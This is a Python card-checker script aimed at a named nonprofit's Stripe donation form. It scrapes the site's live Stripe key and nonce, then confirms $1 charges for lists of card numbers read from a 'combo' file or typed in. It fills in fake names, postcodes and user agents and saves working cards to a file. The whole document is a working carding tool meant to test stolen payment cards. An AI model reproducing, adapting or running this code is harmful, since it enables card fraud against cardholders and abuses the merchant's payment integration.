#Code Stripe Charge 1$ Auto Update
#By : @w9_pa
import requests
import re
from fake_useragent import UserAgent
import random
from faker import Faker
import time
def xst(P):
	try:
		n = P.split('|')[0]
		mm=P.split('|')[1]
		yy=P.split('|')[2][-2:]
		cvc=P.split('|')[3].replace('\n', '')
		P=P.replace('\n', '')
	except:
		return 'Enfint Card Nomber'
	r = requests.Session()
	ua = UserAgent()
	fa = Faker()
	
	url = "https://www.renestingprojectinc.org/donate/support/"
	
	headers = {
	    'User-Agent': ua.random,
	}
	
	response = r.get(url, headers=headers)
	
	pk_live = re.search(r'(pk_live_[A-Za-z0-9_-]+)', response.text).group(1)
	nonce = re.search(r'"create_payment_intent_nonce":"(.*?)"', response.text).group(1)
	
	from requests_toolbelt.multipart.encoder import MultipartEncoder
	data = MultipartEncoder({
	    'action': (None, 'gfstripe_elements_create_payment_intent'),
	    'nonce': (None, nonce),
	    'entry_id': (None, '4513'),
	    'feed_id': (None, '5'),
	})
	
	headers = {
	    'Accept': '*/*',
	    'Accept-Language': 'ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7',
	    'Connection': 'keep-alive',
	    'Content-Type': data.content_type,
	    'Origin': 'https://www.renestingprojectinc.org',
	    'Referer': 'https://www.renestingprojectinc.org/donate/support/',
	    'Sec-Fetch-Dest': 'empty',
	    'Sec-Fetch-Mode': 'cors',
	    'Sec-Fetch-Site': 'same-origin',
	    'User-Agent': ua.random,
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	}
	
	response = r.post(
	    'https://www.renestingprojectinc.org/wp-admin/admin-ajax.php',
	    headers=headers,
	    data=data,
	)
	
	clpayment=response.json()['data']['client_secret']
	pi = clpayment.split('_secret_')[0]
	
	url = f"https://api.stripe.com/v1/payment_intents/{pi}/confirm"
	
	payload = {
	'payment_method_data[type]': 'card',
	'payment_method_data[billing_details][name]': fa.name(),
	'payment_method_data[billing_details][address][line1]': '',
	'payment_method_data[billing_details][address][line2]': '',
	'payment_method_data[billing_details][address][city]': '',
	'payment_method_data[billing_details][address][state]': '',
	'payment_method_data[billing_details][address][postal_code]': fa.postcode(),
	'payment_method_data[card][number]': n,
	'payment_method_data[card][cvc]': cvc,
	'payment_method_data[card][exp_month]': mm,
	'payment_method_data[card][exp_year]': yy,
	'payment_method_data[guid]': 'f33e474d-d239-4053-95a3-26964f9f36ff84a473',
	'payment_method_data[muid]': '26787a22-0463-419a-b25a-e5295754233d57b963',
	'payment_method_data[sid]': 'd30951c1-df8c-49b8-8508-20072d41bc667782d1',
	'payment_method_data[payment_user_agent]': 'stripe.js/5f12795ce5; stripe-js-v3/5f12795ce5; card-element',
	'payment_method_data[referrer]': 'https://www.renestingprojectinc.org',
	'payment_method_data[time_on_page]': '100298',
	'payment_method_data[client_attribution_metadata][client_session_id]': '2a727b1f-c336-47ae-bb2e-624577768a1c',
	'payment_method_data[client_attribution_metadata][merchant_integration_source]': 'elements',
	'payment_method_data[client_attribution_metadata][merchant_integration_subtype]': 'card-element',
	'payment_method_data[client_attribution_metadata][merchant_integration_version]': '2017',
	'payment_method_data[client_attribution_metadata][wallet_config_id]': '68d7335f-2cea-409e-a232-0b66727cb513',
	'expected_payment_method_type': 'card',
	'use_stripe_sdk': 'true',
	'key': pk_live,
	'_stripe_version': '2020-08-27',
	'client_attribution_metadata[client_session_id]': '2a727b1f-c336-47ae-bb2e-624577768a1c',
	'client_attribution_metadata[merchant_integration_source]': 'elements',
	'client_attribution_metadata[merchant_integration_subtype]': 'card-element',
	'client_attribution_metadata[merchant_integration_version]': '2017',
	'client_attribution_metadata[wallet_config_id]': '68d7335f-2cea-409e-a232-0b66727cb513',
	'client_secret': clpayment,
}
	
	headers = {
	    'authority': 'api.stripe.com',
	    'accept': 'application/json',
	    'accept-language': 'ar-US,ar;q=0.9,en-US;q=0.8,en;q=0.7',
	    'content-type': 'application/x-www-form-urlencoded',
	    'origin': 'https://js.stripe.com',
	    'referer': 'https://js.stripe.com/',
	    'sec-ch-ua': '"Chromium";v="139", "Not;A=Brand";v="99"',
	    'sec-ch-ua-mobile': '?1',
	    'sec-ch-ua-platform': '"Android"',
	    'sec-fetch-dest': 'empty',
	    'sec-fetch-mode': 'cors',
	    'sec-fetch-site': 'same-site',
	    'user-agent': ua.random,
	}
	
	response = r.post(url, data=payload, headers=headers)
	reqend = response.json()
	if reqend.get("status") == "succeeded":
  	  return "Order completed"
	if reqend.get("status") == "requires_action":
		return '3D Secure authentication'
	error = reqend.get("error") or \
	reqend.get("last_payment_error") or {}
	message = error.get("message", "Unknown error")
	code = error.get("code", "UNKNOWN")
	return f"{code} | {message}"
		
if __name__ == '__main__':
	Getat = 'Stripe Charge 1$'
	print(f'Cheker {Getat}\n\n\n')
	Br = input('Enter Numer (Manual : 1 - Combo : 2) : ')
	if Br == '1':
		try:
		    while True:
		        ar = input('Enter Card ( n | mm | yy | cvc ): ')
		        resulti = xst(ar)
		        if "Order completed" in resulti:
		            with open('Charge Card.txt', "a") as f:
		                f.write(ar +f': {resulti} > {Getat}\n')
		
		        print('Response: ' + resulti)
		        time.sleep(5)
		except Exception as e:
		    print('Error -', e)
	else:
		noy = 0
		cr = input('Enter Name Combo: ')
		with open(cr, "r") as f:
			crads = f.read().splitlines()
			print('Wait Checking Your Card ...\n')
			for P in crads:
				noy += 1
				try:
					resulti = xst(P)
				except Exception as e:
					resulti = f'Erorr {e}'
				if "Order completed" in resulti:
					with open('Charge Card.txt', "a") as f:
						f.write(P + f': {resulti} > {Getat}\n') 
				print(f'[{noy}] ' + P + '  >>  ' + resulti)
				time.sleep(7)